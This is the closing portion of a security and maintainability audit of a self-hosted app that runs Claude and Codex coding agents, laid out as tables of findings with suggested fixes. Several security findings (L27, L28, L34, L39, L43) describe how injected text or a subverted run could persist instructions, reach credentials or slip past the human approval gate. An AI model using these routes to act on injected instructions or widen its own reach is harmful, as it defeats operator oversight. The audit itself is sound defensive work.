| L18 | Event-log retention is one unbatched synchronous `DELETE` that also runs at boot, with no `run_events(ts)` index and no `journal_size_limit`. | `retention.ts:176-185, 1481-1486` | The first sweep on a large, upgraded install could stall the event loop. Verifiers found the scale overstated, and the unbatched delete is not argued for in the docs. Fix: batch with LIMIT, index, cap per-run events. |
| L19 | Nothing takes a backup automatically; no pre-migration snapshot, though the DB is the only copy of the install's state. | `docs/backup-and-restore.md`, `db.ts:3319-3361`, `README.md:279` | `/api/status` reports backup age, and the updater backs up before an update (a verifier corrected the "no undo on upgrade" claim). Fix: owner-gated daily `VACUUM INTO` and a snapshot before destructive migrations. |
| L20 | `backup-db.mjs` leaves a `.partial` on failure that `--keep` never prunes; `restore-db.mjs` holds no lock and decides liveness from one heartbeat read. | `backup-db.mjs:201-231, 44`, `restore-db.mjs:118-257` | Litter when disk is short; a narrow race could replace the DB under a freshly started server. Fix: catch/unlink and a restore-in-progress claim. |
| L21 | Retention docs say `plan_observations` is kept while `migrate()` drops it; the folder-claim doc's `activeRuns()` status list omits `waiting-for-stack`; the README VACUUM recipe needs network and can pick another instance's volume. | `docs/agent/retention/tables.md`, `db.ts:2570-2582`, `orchestrator.ts:4777-4783`, `README.md:535-546` | Misleads maintainers. Fix per the sources. |

**Security (lower)**

| ID | Finding | Where | Why / fix |
|---|---|---|---|
| L22 | Session revocation is not enforced at the gate: sign-out cannot end a copied cookie, and the "N sessions" badge can read 0 while copies work (acknowledged in code, UI copy and GapRegister). | `middleware.ts:200-204`, `sessions.ts:87-92`, `EnvBlock.tsx:142-160` | The cookie lasts up to 24 h. Fix: a server-held epoch the edge can read, or label the badge "issued". |
| L23 | The session cookie's HMAC is keyed directly by `UF_AUTH_TOKEN`, so one captured cookie lets someone brute-force a short token offline. | `sessionToken.ts:76-94, 104-111`, `authGuard.ts:70-86` | Rate limits do not apply offline; a short token is only a boot warning. A verifier scoped it to short tokens and plain-HTTP LAN installs. Fix: a domain-separated subkey, enforce a minimum length, and document the offline case. |
| L24 | Unauthenticated `/api/login`, `/api/logout` and the capability-gated `/api/mcp` parse request bodies with no size cap, while OTLP got `readCappedBody` after the S5 finding. | `login/route.ts:120`, `logout/route.ts:69`, `mcp/route.ts:469`, `otlp.ts:182` | A resource-exhaustion path in the process that supervises all runs. Next's own buffering cap was not checked, so the real bound may be about 10 MB. Fix: reuse `readCappedBody`. |
| L25 | The sign-in page shows a 429 lockout as "Invalid token" and discards `Retry-After`. | `login/page.tsx:36`, `login/route.ts:63-112` | The operator retypes a correct token during a lockout, and anyone can hold the lock up. Fix: branch on 429. |
| L26 | Auth edges: `UF_STATUS_TOKEN` has no length check, no limiter and no boot warning on an exempt path; `/api/health` returns more than the exemption comment lists; the PWA manifest sits behind the gate with an untested install flow; stdout refusal logging claims "nothing caps it" but compose rotates at 20 MB x 5; the constant-time compare is copied 3 times; `actorOf` labels by presence of a cookie or Bearer. | `status/route.ts:38-51`, `middleware.ts:157-188`, `manifest.ts:21-26`, `login/route.ts:20-37`, `requestLog.ts:110-120` | Each is small and non-exploitable. Fix: share one compare and cookie reader, add a length warning, and update the comments. |
| L27 | The Codex ChatGPT/API credential (`auth.json`) is readable by every Claude cycle and absent from `docs/security.md` and the sandbox deny list. Per-repo GitHub tokens (`UF_GITHUB_TOKENS`) are in process env, so a concurrent run in another repo can read them from `/proc` (the doc concedes "no boundary between two runs"). | `docker-entrypoint.sh:814-819`, `codexCycleHome.ts:64-71`, `orchestrator.ts:7683`, `childEnvironment.ts:552-560`, `docs/security.md:506-514` | The token-scoping bullet lacks the qualifier. Fix: deny-list `auth.json` and local-provider key files, state the caveat, or deliver tokens via a per-cycle credential file. |
| L28 | Enabled plugins are pinned by path, not content, inside agent-writable mounts, and their hooks load into every cycle. | `plugins.ts:384-399, 467-481`, `orchestrator.ts:9815`, `docs/security.md:389-392` | After one subverted run an enabled plugin becomes a persistent foothold. Fix: hash at enable time or copy into a root-owned directory. |
| L29 | The sandbox mount-point fill runs as root before every Claude cycle and chat turn even when no sandbox is configured, and the vault-search script runs unsandboxed at the agents' uid with `HOME` kept. | `orchestrator.ts:7629-7631`, `sandboxMountPoints.ts:485-502`, `vaultPointer.ts:983-993, 1075-1099` | Both are privileged paths into agent-writable trees on every install. Fix: skip the fill when the managed policy is `none`, and give the search an empty `HOME` or a bwrap profile. |
| L30 | The sandbox "on" state is a reading of the managed-settings file, with no preflight that bubblewrap can start. | `sandbox.ts:301-345`, `docker-entrypoint.sh:765-835`, `docs/security.md:276-307` | A prior incident (15 h, 214 failed Bash calls, $407) motivated a post-hoc marker matcher. The docs openly call enabling it "an experiment". Fix: a boot or first-cycle self-test. |
| L31 | The root server has Docker's default capability set and no `no-new-privileges`; the sandbox seccomp loosening comes on top. | `docker-compose.yml:65, 607-664`, `proposals/CustomStacks/09-option-full-pty.md:143-146` | Thin defence in depth. Fix: `cap_drop: [ALL]` with the needed few re-added, plus `no-new-privileges`. |
| L32 | Two different `uf-seccomp.json` files exist; the shipped one has ungated `clone`, `unshare`, `mount`, `umount2` and `pivot_root`, while the verification tooling checks the narrower probe copy. Nothing tests the shipped file. | `uf-seccomp.json`, `scripts/sandbox-probe/uf-seccomp.json`, `seccomp-diff.mjs:44`, `make-seccomp-profile.py:55-85` | The audit trail is attached to a file that is not the one in use. |
| L33 | `parseVerifyCommand` does not refuse quotes, contradicting its docs and a test comment, so the Land gate runs a different argv than the operator typed. | `verifyCommand.ts:13, 23-37`, `landGate.test.ts:209` | No injection (no shell), but the gate may pass or fail for the wrong reason. Fix: refuse quotes or implement quoting. |
| L34 | Dreaming's unattended `bypassPermissions` writer is fed unsanitised transcript and report text in bare triple-backtick fences, on a stock install with no sandbox, and its output is later pasted into every run's prompt for that repository. | `dreamingRun.ts:579, 216-222`, `dreamingProjects.ts:361, 404-412`, `docs/agent/dreaming/the-writer.md`, `docs/agent/security/vault-write-boundary.md` | "The prompt is the enforcement" (their words). It is default-off, but the Settings notice does not describe the risk. Verifiers noted the stall rationale for `bypassPermissions` is sound but a narrow `--allowedTools` grant was not weighed. Fix: use `acceptEdits` plus an explicit allowlist, require the sandbox, and use un-forgeable delimiters. |
| L35 | Dreaming stores and quotes raw tool errors (600 bytes) and run reports (3,000 chars) with no secret redaction, into the vault (possibly git or iCloud) and SQLite rows that are never pruned. | `dreaming.ts:395-437`, `dreamingRun.ts:249`, `dreamingLedger.ts:101`, `db.ts:2765-2780` | The corpus is every project's transcripts. Verifiers narrowed two of the claimed persistence paths. Fix: a redactor, retention for samples, and a Settings notice. |
| L36 | The project pass shares the Dreaming switch but is outside the ledger, retraction list, Settings notice and pane. | `DreamingSection.tsx:15-33`, `dreamingLedger.ts:155-190`, `dreamingProjects.ts:493-500`, `docs/agent/dreaming/project-pass.md` | For a non-git vault, project edits have no retraction path, and consent text covers a narrower feature. Fix: parse `PROJECT` lines into a ledger and update the copy. |
| L37 | A failed or crashed writer run still claims its signatures, and project-pass claims have no release path. | `dreamingLanding.ts:133-189`, `dreamingRun.ts:631-637` | A transient failure silently costs a night's signatures and up to 7 days of unread reports; the earlier E2BIG night needed hand deletion. Fix: claim only on a completed run or a parsed report. |
| L38 | Dreaming is welded to the author's vault layout (`CLAUDE.md` §8, `1 Projects/`, `seeded_by`) with no preflight, and a refused landing silently stops the pipeline. | `dreamingRun.ts:189-205, 345-355, 420-444`, `dreamingProjects.ts:445-448`, `dreamingLanding.ts:160-165` | On other vaults the night spends up to `dreamingMaxCostUSD`, writes nothing and marks failures handled. Fix: preflight, configurable conventions, a notify on first refusal. |

**Task board, chat, workflows, agents**

| ID | Finding | Where | Why / fix |
|---|---|---|---|
| L39 | Other runs' notes reach work cycles whole and unfenced (the reviewer path fences them), are permanent, and there is no write quota on agent-filed tasks, notes or edges. | `mcpTools/taskboard.ts:494-499, 653-663, 935-1000, 1270-1330`, `review.ts:1152-1195`, `taskComments.ts:387-405` | A confused or injected run can leave a durable instruction. Verifiers said the scope is already narrowed. Fix: fence or count other runs' notes, add per-run caps and an operator redact. |
| L40 | The docs say a stale claim is released "against a run whose status you can see on the same screen", but the board shows only "Held by `<id>`", no holder-run status. | `docs/taskboard.md:28-31`, `app/tasks/page.tsx:262-309`, `orchestrator.ts:8890-8906`, `validation.ts:1566-1591` | Claims outliving their run are common (claim is not gated on `taskboardForRuns`). Fix: join holder status into the task DTO. |
| L41 | Task API strictness: PATCH answers 200 for unknown keys and restated claims, and does not check `claimRunId`; a validator verdict as a bare JSON object fails to parse if its reason contains `{}` (and a parse failure closes the task); task dependencies are advisory, and a deleted dependency lifts the block; closed tasks are re-read and re-sorted in full every 10 s; `claimed_by_run_id` is unindexed. | `tasks.ts:1303-1378, 2049-2090`, `validation.ts:242-251`, `taskDeps.ts`, `db.ts:2988-3007`, `app/tasks/page.tsx` | Mostly opt-in or small today. Fixes are as stated in each. |
| L42 | In chat, `endTurn` is not scoped by `turn_seq`, so a superseded child's progress event can end the next turn and revoke its token. Child stderr is bounded per chunk only and keeps the head, and the `progress` map is never cleared despite its comment. | `chat.ts:889-920, 1591-1596, 1772-1860` | Narrow trigger (install limit tripped plus a quick retry). Fix: pass `turn_seq` into `endTurn`. |
| L43 | The proposal card clamps `task` to 3 lines, there is no length cap on proposal text, and "Approve N" is the main flow. | `ChatPanel.tsx:2508, 2700-2725`, `chatProposals.ts:1334-1353` | The human gate is weakest exactly where injected text rides; the code admits it. Fix: a length cap and a visible "N more characters". |
| L44 | Scheduled runs have no alerting (non-start outcomes live only on the schedule card) and no wall-clock bound, so one wedged merge/review/gate turns an hourly schedule into a silent no-op. | `schedules.ts:456-540, 949-1000`, `budget.ts:1038-1045`, `workflows.ts:6370-6385`, `notify.ts:512` | The failure is invisible, which the code itself calls the expensive kind. Fix: notify on `unbudgeted`/`refused`/overlap streaks, and add an instance duration limit. |
| L45 | A restart or sleep skips a daily or weekly window permanently (2-minute grace; documented decision with no opt-in catch-up). | `schedules.ts:366-373, 456-540, 1169-1205` | Costly for sleeping laptops. Fix: a per-schedule "run once if missed within N h" option. |
| L46 | Saving a workflow is last-write-wins (no `updated_at` check), and the "only/first unattended start" claim is false because Dreaming also starts a billed run from a timer. | `workflows.ts:721-745`, `api/workflows/[id]/route.ts:63-88`, `schedules.ts:27, 711`, `docs/workflows.md:1260`, `dreamingRun.ts:570-590` | Lost edits on a graph that may run unattended; the schedule invariants "nothing to raise it with" do not obviously carry to Dreaming. The "On a schedule" doc also omits that any Codex or local block makes a workflow unschedulable. |
| L47 | A saved agent's model is never checked against the catalogue at any door, so typos or switched-off models pass every door and die at first spawn. | `api/runs/route.ts:337-359`, `orchestrator.ts:5425-5439, 5560-5580`, `agents.ts:347-353` | Exactly what the catalogue exists to prevent; both verifiers confirmed. Fix: `modelRefusal` on the agent model in `createRun`. |
| L48 | The local provider has run end to end against one server (Splash, the author's) five days after the Pi swap (2026-11-28), with a hard-coded "Start llcal and Splash" error and leftovers from the removed harness (stale `/v1` error text, dead `LOCAL_CLAUDE_CONFIG_DIR`, unused `tool_references` column). | `localProvider.ts:84-89, 142, 307`, `piCycle.ts`, `docs/verification/other-providers-local-pi.md:77-83`, `db.ts:3209` | Acknowledged ("Only Splash answered a Pi cycle"). Fix: neutral text, test one other server, and clean the dead code. |

**API layer and frontend**

| ID | Finding | Where | Why / fix |
|---|---|---|---|
| L49 | `PUT /api/settings` ignores the repo's own body-typing rules: `String(body.x ?? "")` and `Boolean(...)` coercion on about 12 fields, unknown keys silently dropped. | `settings/route.ts:242, 444, 514, 519, 631, 791-807, 844`, `branches/queue/route.ts:125` | API clients can store `"[object Object]"` as a billed prompt or turn Dreaming on with `"false"`. Fix: `optionalStringField`/typeof checks, a 400 on unknown keys, a table-driven test. |
| L50 | API structure: admission validation is per-door in route files (8 commits in two days each added one door's copy); `apiTypes.ts` is a hand mirror with no compiler check (the "no `node:fs`" rationale does not apply to `import type`); run payloads are the DB row minus a denylist; refusal conventions are mixed (400 for state conflicts, 200 with `ok:false`, so MCP callers see a refused stop as success). | `api/runs/route.ts:84-532`, `apiTypes.ts:1-6, 1158-1180`, `runs/route.ts:150-162`, `operator/mcp/route.ts:209-232` | The cheap fixes: a single `admitRun(input, door)`, `Expect<Equal<...>>` assertions, an allowlisted run DTO, and mark `ok:false` as `isError`. Verifiers said a related docs "decision" lens applies to the per-door claim; no test enumerates the doors. |
| L51 | API hygiene: settings changes leave only a body-less `request_log` row (no durable record of what changed); no test walks routes for `auditMutation` or pins the exempt-path list; `operator/mcp` has no route-level test; Cache-Control is applied by hand to some polled routes; `createRun` faults map to 400; `priority` accepts `null` as 0; `touched` routes return 200 for an unknown run. | `settings/route.ts:966`, `requestLog.ts:243-286`, `operator/mcp/route.ts`, `http.ts:1-26`, `priority/route.ts:28-36` | Small each. |
| L52 | The live run page does O(n) work per event (copies the array, re-runs `describeEvent` over all events) and per second (1 Hz re-render of about 1,700 lines), with no memoisation or virtualisation. Polls never pause on hidden tabs. The Markdown inline regex is quadratic on long unclosed-bracket lines (about 1 s at 60 KB). | `runs/[id]/page.tsx:880, 1026, 1040-1048, 1157-1163, 2477`, `poll.ts:28-38`, `Markdown.tsx:412-436` | Multi-hour runs get sluggish. The 1 Hz clock and polls are not measured on a real browser. Fix: cap or window the client log, memoise, pause polls on `document.hidden`, and bound inline constructs. |
| L53 | There is no error boundary, `error.tsx`, `not-found.tsx` or `loading.tsx` anywhere. | `src/app` | One render-time TypeError unmounts the whole tree (including the Stop controls) and polling re-feeds the bad data. Not mentioned in any doc. |
| L54 | `text-ink-faint` is 3.19:1 on the light page background (below WCAG AA) but is used 112 times, 57 at 11-12 px, for real instructions. | `globals.css:64`, `account/page.tsx:153, 199`, `ClaudeAccount.tsx:259`, `docs/verification/interface-styles.md:44-58` | The token was set for disabled and decorative marks. Fix: move informational text to `ink-muted` or darken the token. |
| L55 | Giant single-function page components (`NewRunPage` about 2,390 lines with 49 `useState`; `RunDetail` about 1,690; `WorkflowEditor`; `ChatPanel` about 1,580), all 29 pages are `"use client"`, there is no `next/dynamic`, and the new-run form has no draft or `beforeunload` protection while Settings and WorkflowEditor do. | `runs/new/page.tsx:479-2871`, `runs/[id]/page.tsx:868-2561`, `WorkflowEditor.tsx`, `ChatPanel.tsx:447-2030` | Re-render cost and change risk. Bundle size not measured here, though the build output shows modest first-load JS. |

**Tests and CI**

| ID | Finding | Where | Why / fix |
|---|---|---|---|
| L56 | 51 tests (land, merge queue, resolution) fail on any machine without a global git identity (6,129 pass / 51 fail without, 6,180 / 0 with), because the app's own squash/merge path relies on ambient `user.name`. A second suite, `sandboxMountPoints` ("the lists against the installed CLI"), fails outside any test (the reporter prints it separately) when the installed `claude` is newer than the Dockerfile pin; the `# fail` headline reads 0 while the exit is non-zero. | `landAfterSquash.test.ts:36-47`, `landState.ts:1411`, `Dockerfile:176`, `sandboxMountPoints.test.ts:434-470` | Measured on a scratch copy. The identity dependency is partly mitigated in the image. The CLI canary is intentional, but should skip unless the version matches the pin, and CLAUDE.md should list both as environment traps. |
| L57 | No coverage tooling; Node's built-in coverage fails on this suite. By one hand-rolled V8 merge about 55 of 95 route handlers are never loaded by any test and `mcpTools/reads` is about 32% covered (approximate). | `package.json`, `tsconfig.test.json` | The "silent failures are pinned" claim cannot be measured. Fix: a `c8` script and publish the number. |
| L58 | CI never boots the image or runs `smoke-pages`; `docker.yml`'s path filter omits `docker-entrypoint.sh`, `uf-seccomp.json` and `scripts/*.mjs` that the Dockerfile COPYs; the 1,358-line root entrypoint is covered only by text-match tests and a few stubbed blocks, with no `sh -n` or shellcheck; tests run on the runner's git, not the image's 2.39.5 (17 skip on that same git). | `.github/workflows/docker.yml:18-33, 85`, `ci.yml`, `deployment.test.ts` | README states "CI never starts the container" as a decision, but not why a stub-CLI boot-and-health check is out of scope. Fix: a boot-and-health job, `sh -n`/shellcheck, widen the paths. |
| L59 | Test style: about 2,400 `assert.match` calls pin message wording; `deployment.test.ts` (3,033 lines) asserts on source text; there is no shared test harness (the env-pinning ritual is copied across about 80 files; `repoRoot()` in 6, the git-identity block in 41); tests compile as CommonJS while the app builds ESM/bundler; fixed sleeps back a few negative assertions; per-test "grounds" docs (about 900 KB) must be kept in step and cause merge conflicts. | `deployment.test.ts:63-64, 1079-2000`, `workflows.test.ts:424-500`, `docClaims.test.ts`, `reviewBlockRun.test.ts:696-700`, `docs/agent/testing/` | Maintenance cost; a green `deployment.test.ts` shows file text agreement, not container behaviour. Fix: a shared `testEnv()` helper and fewer wording pins. Verifiers noted much of the docs overhead is a recorded design choice. |

**Supply chain, deployment, process**

| ID | Finding | Where | Why / fix |
|---|---|---|---|
| L60 | Image supply chain is pinned by version, not digest: `node:22-bookworm-slim` by tag, four global `npm install -g` CLIs with only a top-level pin (transitive deps float, install scripts on except Pi), gh/uv checksums fetched from the same release, Actions by tag, Chromium from Playwright's CDN. | `Dockerfile:6, 29, 40, 190-206, 265-280, 394, 424, 515-516, 581, 592`, `ci.yml:51-53` | Two builds of one commit can differ, in an image that holds credentials. A normal hobby-project risk with high-consequence content. Fix: digest-pin, install CLIs from a committed lockfile, pin Actions by SHA. |
| L61 | The pinned Claude CLI (2.1.319) is about 4 weeks and 16 releases behind latest (2.1.335), Codex 0.153.4 about 3 months behind, and nothing tracks this. The metering core rests on undocumented surfaces (transcript JSONL, stream-json/OTLP, `/api/oauth/usage`, Codex rollouts, env names read "out of the binary"), with no recorded-sample parser test in CI. The last bump landed inside an unrelated commit. | `Dockerfile:393-394, 423, 580-593`, `docs/agent/environment/image-binaries.md`, `planUsage.ts`, `backgroundWork.ts:27` | Silent metering drift is the documented risk. Fix: a bump checklist, a scheduled pin-vs-registry report, and recorded-sample replay in CI. |
| L62 | No distribution or release story: no tags, releases, changelog or SECURITY.md; the in-app updater installs the tip of `main` (whatever 89% agent-authored commits landed), with the code-only part of a commit running as root and outside the host fingerprint approval; the update-on-Linux and launchd paths are on the "not yet verified" list. | `docs/updating.md:51-66`, `scripts/updater/uf_updater.py`, `package.json:3` (0.1.0), `docs/verification/container-and-environment-deployment.md:127-139` | The docs are candid about this. A health check catches boot failures, not behavioural regressions in guards or metering. Fix: tag releases, let the updater track tags, add SECURITY.md. |
| L63 | First-run traps: the Linux `UF_UID` default of 1000 is undetected at boot (`configCheck` tests only server-side `DATA_DIR` writability) and the data-dir error text still points at the removed `UF_UID` fix; the default 9 GiB `mem_limit` and 4 concurrent runs exceed a typical Docker Desktop VM; Windows has never been run by its author and macOS was measured on OrbStack only. | `configCheck.ts:204-239`, `docs/install.md:572-585, 609-612, 1081-1146`, `docker-compose.yml:322-333, 719-725` | The most common Linux first-install failure is quiet; the VM-wide OOM incident (2026-09-07) is documented but not mentioned in the quick start. Fix: boot-time `setpriv ... test -w` checks and a VM-memory warning. |
| L64 | `.dockerignore` leaves `docs/`, `proposals/`, `scratch/`, `bench/` and `scripts/validator-spike` in the build context, so docs-only commits (the dominant type) rebuild the Next layer on every update. | `.dockerignore`, `Dockerfile:33-35` | Wasted minutes per update. Fix: add them. |
| L65 | First-run guidance points the wrong way: the FirstRun card and `configCheck` tell Docker users to change `CLAUDE_HOME` (compose hard-codes it; the real knob is `HOME` or `UF_CLAUDE_DIR`), and the "No percentages available" notice says "Sign in with `claude`" (the container's own login via Settings is what matters). Also, pointing the workspace at a repo root silently loses isolation unless `.gitignore` covers `.uf-worktrees/`, while the form still offers "Own branch"; the only notice is a log line after the run starts. | `app/page.tsx:208-246`, `configCheck.ts:227-245`, `UsageNotices.tsx:72-90`, `orchestrator.ts:2892-2905, 5157-5176`, `runs/new/page.tsx:853-859` | The highest-value first-run actions are discoverable only from docs. Fix: name the real knobs, link to Settings, add a signed-out pre-flight on `POST /api/runs`, and pre-flight the isolation downgrade in the form. |

**Docs, licence and repo**

| ID | Finding | Where | Why / fix |
|---|---|---|---|
| L66 | Doc claims drifted from code: "deliberately short list of pure functions" (CLAUDE.md:31-34, `the-bar.md`, `testing.md:12`, plus a stale "185 test files" count and an `orchestrator.test.ts` header that says it covers only the folder-collision predicate); `limits-and-accuracy.md` says both "exact" and "a floor" and still says cache reads "bill at 0.1x"; README says breakdowns by "skill and reasoning effort" (removed 2026-11-08), "eleven events" (about 18), "no claude child ever produced NEEDS_REVIEW" (a Haiku Dreaming run did); the "eighty-odd" globalThis keys is 94; `db.ts` says about 50 `addColumn` (139); README trust summary omits host-side git-config execution; "Not yet verified" items contradicted by the tree (`/data` "0777", an unbuilt image layer); the README omits Codex, local models, Taskboard, Knowledge, Dreaming and stacks entirely. | `CLAUDE.md`, `docs/agent/testing/the-bar.md`, `limits-and-accuracy.md:15, 49, 82, 101`, `README.md:27-29, 299, 985`, `container-and-environment-deployment.md:225-238` | This is the product's calibrated-honesty pitch. Fix: correct the specific lines, and generate counts from source or drop them. |
| L67 | Documentation form: 8 files over the 20 KB cap (largest 22.3 KB), single paragraphs of 5-15 KB, and `file.ts:NNN` citations that rot (6 comments cite `orchestrator.ts:373`, the real line is 787; 631 `orchestrator.ts:NNN` references; 227 of about 4,756 proposals citations point past end of file; 12 of the last 168 commits are citation repairs). Two docblocks sit above the wrong function (`selectPromotable`'s rationale on `queueOrder`; `setRunAside` and `costBaselineFor`). Docs-only changes also bust the Docker cache. | `docs/agent/**`, `orchestrator.ts:5705-5728, 13573-13599`, `contextSamples.ts:606`, `dreaming.ts:297` | CLAUDE.md tells editors to trust these. Fix: cite symbols, add a 30-line CI check, split oversize files into one rule per bullet, and a human "architecture in 15 minutes" page. Verifiers noted proposals and dated records are mostly where the rot sits. |
| L68 | Licence and contribution terms: the licence says "contact the copyright holder" but gives no address; 2(b) ("use by or on behalf of a business or other organisation") covers the product's own main use but the README does not warn; no CONTRIBUTING, CLA/inbound terms or NOTICE; one external contribution exists; a moby-derived seccomp profile ships with no attribution; the MIT-to-source-available relicense happened about 3 hours after the first commit. | `LICENSE:12-35`, `README.md:1135-1156` | Not legal advice. Fix: add a contact, a plain statement on workplace use, CONTRIBUTING and NOTICE, and a lawyer's glance. |
| L69 | Repo hygiene: `repoSpend.ts` (2 raw NUL bytes) and `canvasGraph.ts` (1) show as binary in git, so diffs and `git grep` skip them; `scratch/` has 73 tracked files (4.2 MB, mostly PNGs); `scripts/validator-spike/` holds about 2.7 MB of captured prompts and diffs, 15 of 40 case files from other projects (VisualMerge, VibeHub, GHtranslator and others), in a repo `.gitignore` calls public; dated records (`HEALTH-CHECK.md`, `SHIPPED-UnattendedOperation.md`, `needs-review.md`) sit at the root. | `repoSpend.ts:40, 216`, `scratch/`, `scripts/validator-spike/`, `.gitignore:57-61` | The NUL fix is a one-liner (`\u0000`). The validator-spike content is an IP/brief leak only if those sibling repos are private (not checked). Fix: replace NULs, move evidence out, confirm the siblings are meant to be public. |
| L70 | Process and tooling: no ESLint or Prettier (`ignoreDuringBuilds`), 80 `as unknown as`, about 212 bare `catch {}`; scope sprawl (13 nav panes, 12 settings sections, about 66 settings keys, 95 routes) with default-off features always in nav, image and docs; config split across four layers (`.env.example`, compose, entrypoint, `config.ts`; about 58 `UF_*` names); mixed logging styles (`opsLog` vs about 60 prose `console.*`) and a 500-row `ops_events`; one human committer (11%), board-task IDs (465 references) point into the app's own database. | `next.config.ts:41`, `package.json`, `panes.ts:57-105`, `ops.ts:115`, `db.ts:146` | Style consistency currently comes from one author, not tooling. Fix: `no-floating-promises` and `switch-exhaustiveness-check`, tiering of optional modules, and a short human ownership guide. |
| L71 | Features an operator would expect: threshold alerts with no run active, browser notifications, workflow/template export (README: "not in git, not in a file, not in an export"), an API reference for 95 routes, multi-user (M2 in the GapRegister), i18n. | `notify.ts:95-130`, `proposals/GapRegister/04-missing-features.md` | Mostly acknowledged. The two that serve the product's stated value are threshold alerts and workflow export. |
| L72 | Dead weight: the retired prior-read experiment ended 2026-11-10 but still runs `recordLiveSiblings` per segment and carries about 4,400 lines of holdout code plus a 17 KB doc; the A/B holdout (`holdoutOf`) is hard-wired with no off switch and withholds the vault pointer from half of runs where a vault is configured; the read-back route reads three tables in full, uncached. | `orchestrator.ts:8999-9013`, `priorReads.ts:215, 342`, `holdoutInference.ts`, `holdoutReadback.ts`, `api/holdout-readback/route.ts` | Any other install takes part in an author's experiment. Fix: a setting to turn it off, skip the bookkeeping, fold the doc into a note. |

### Info (minor or already-bounded observations)
- `createRun` does up to about six synchronous git probes (20 s timeout each) plus a 20k-entry directory walk on the one event loop. This is deliberate for atomicity and not bounded in aggregate.
- The offset cache detects only shrinkage, so a same-size or larger in-place rewrite is invisible. A transcript-cache cliff exists at 500k records (with a status field that does expose cache stats). The Codex guard path uses Claude's fixed 5-hour test (latent). The `planUsage` in-flight promise is module-scoped, not on `globalThis`. The usage URL ignores `ANTHROPIC_API_BASE` and proxies, and the README's "no third-party service" privacy line is narrower than the real egress surface.
- Settings quirks: typing 0 on per-child dollar caps means off, and a fraction of exactly 1 reads as 100% while 1.5 reads as 1.5%. The vault gate and reviews sit outside the install ledger.
- `SCHEMA_VERSION` has been 1 since introduction (including across a destructive `DROP`), so the rollback-detection path has never been armed. Server-lock claim and renewal are read-then-rename, not atomic. Chat, review and run rows are permanent by design (GapRegister O5).
- Workflow instantiation is "all or nothing" by compensating rollback, not by transaction. The run route's header comment contradicts itself. The retraction list can name a note the operator wrote before Dreaming. The recurrence scan includes Dreaming's own transcripts. The vault-skill steering claim rests on three single runs. The Knowledge index walks the vault synchronously on every request.
- Certification treats a null review model as "frontier", and the reviewer reads attacker-influenced text. Saved-agent and built-in-name measurements are from CLI 2.1.226 while the pin is 2.1.319. The model decider depends on an unpublished "LocalDecider" service. Global CLI installs have only a top-level pin.
- `get_run_diff`'s per-subject scoping is defence in depth only on a stock install. The environment denylist is hand-copied 8 times (4 test-pinned). `runTasks.ts` collides in name with the board's `run_tasks`. `format.ts` mixes formatters with domain rollups. The live-runs SSE handler lacks the run page's try/catch. Docs say AppShell holds the app's "one keyboard listener" (there are three).
- Entrypoint `$(echo ... | tr ...)` splits are glob-expandable and one extension "already installed" test is a substring match. The `tests` verification log mixes unit-test passes with hand measurements. `apiTypes.ts` has the highest fan-in in the repo (188). About 135 exports are never referenced outside their file (for example `invalidateAccountProfile`, `spawnableAgents`).

## Structural / maintainability analysis

- **File size and the hub module.** The 14k-line `orchestrator.ts` carries 12 concerns (adapters, supervisor, loop phases, interrupts, live ticker, sweeper, reopen, fleet, shutdown, boot reconciliation, admission, worktree and slot allocation). The Nov 30 phase split moved code into functions, not modules, so `buildCycle` is still 752 lines. The consequence is a large blast radius and string-keyed shared state. Prior art in the same repo (`land*.ts`, `workflowSpec.ts`) shows the extraction pattern works, so the path is clear.
- **Flat `src/lib`.** 222 production files in one directory plus 222 test files. The module map and doc indexes compensate for what directories would provide. Grouping `land*`, `workflow*`, `chat*`, `dreaming*`, `pi*` and `codex*` into subfolders would cost little.
- **Import cycles are a build-reliability issue, not only taste.** The 12-module SCC plus the TDZ failure (H3) and an earlier NaN-constants incident show module-evaluation order is already load-bearing.
- **Docs volume.** About 8.6 MB of markdown (roughly one byte of docs per byte of source), written for agent readers, in single 5-15 KB paragraphs. It is high quality, but a human cannot review it, and the drift findings (M10, L66, L67) show nothing mechanically ties it to code. `docClaims.test.ts` guards counts and indexes only. Citations rot at about one repair commit in fourteen.
- **Test strategy.** The suite is big, real and stable, but described as small. It is strongest on logic and weakest on interaction (UI), on the shipped image (git version, CLI pin, entrypoint) and on route handlers (about 55 of 95 never loaded, by one approximate measure). Many assertions pin wording. The test docs duplicate the tests' own docblocks.
- **Scope sprawl.** The usage meter is about 2% of the source. Everything else was added because an agent could add it (this is the audit's reading, not the creator's words). Optional subsystems each add attack surface, image weight, boot complexity and docs. A tiered build (meter only / orchestrator / optional modules) would make the project evaluable by outsiders.
- **Provider branching.** About 133 string comparisons across about 40 files (M11) make adding or changing a provider a grep exercise.
- **Validation placement.** Domain refusals live in route handlers, per door, so each new door re-pays the cost. The git history shows 8 commits in two days adding the same two refusals one door at a time. A single `admitRun` is the structural fix.
- **Process.** No linter, no release process, no changelog, one human committer, 89% agent commits, board-task IDs in comments that point into a database outside the repo. Knowledge sits in docs and agent context, not in several people's heads.

## Gaps

**Product**
- First-run guidance (L65) and an install story for non-Linux-first-user hosts (L63).
- Threshold alerts with no run active, workflow export, a route reference (L71).
- No stated product position on plan terms, or on which auth mode to use for fleets (M8).
- Several shipped subsystems are absent from the README.
- Dreaming and the model decider are effectively single-user features (L38, I-list).
- No default aggregate dollar cap (L12) and the install limit is admission-only (L11).

**Docs**
- A short human-readable architecture and onboarding path.
- A "what each child can reach" matrix in `security.md` (the reach list lacks the chat child's `Bash`, the Codex credential, host hooks, `/backups` and `.git/config`-planted commands).
- A pin-bump checklist and a statement of which docs are dated records.

**Tests**
- UI interaction, route handlers, the shipped container, git-version coverage, coverage reporting, an import-cycle check, a test for every mutating route being wrapped in `auditMutation`, the middleware exempt-path list, `operator/mcp`.

**Ops**
- Automatic backup and pre-migration snapshot, a retention batch strategy, a cycle check in CI, a scheduled audit and dependency-bump job, a Linux updater unit and verification, and a boot-time uid and memory sanity check.

**Process**
- Tagged releases and a changelog, SECURITY.md, CONTRIBUTING with inbound terms, NOTICE, and a code-review path for the 89% of commits that no human wrote.

## Risks that are not code bugs

- **ToS and upstream policy (M8).** The app reuses the subscription OAuth token directly against an undocumented endpoint and sells unattended high-concurrency use of a consumer plan. Nobody could read the current terms, so this is a risk to check with Anthropic's text, not a conclusion. The README should say where the creator stands.
- **Upstream CLI drift.** The metering core depends on undocumented transcript, stream-json and OTLP formats, an unpublished usage endpoint and CLI env names read from the binary. The pin helps, but the upgrade is manual and tribal, and nothing in CI runs a real or recorded CLI turn through the parsers (L61, L17).
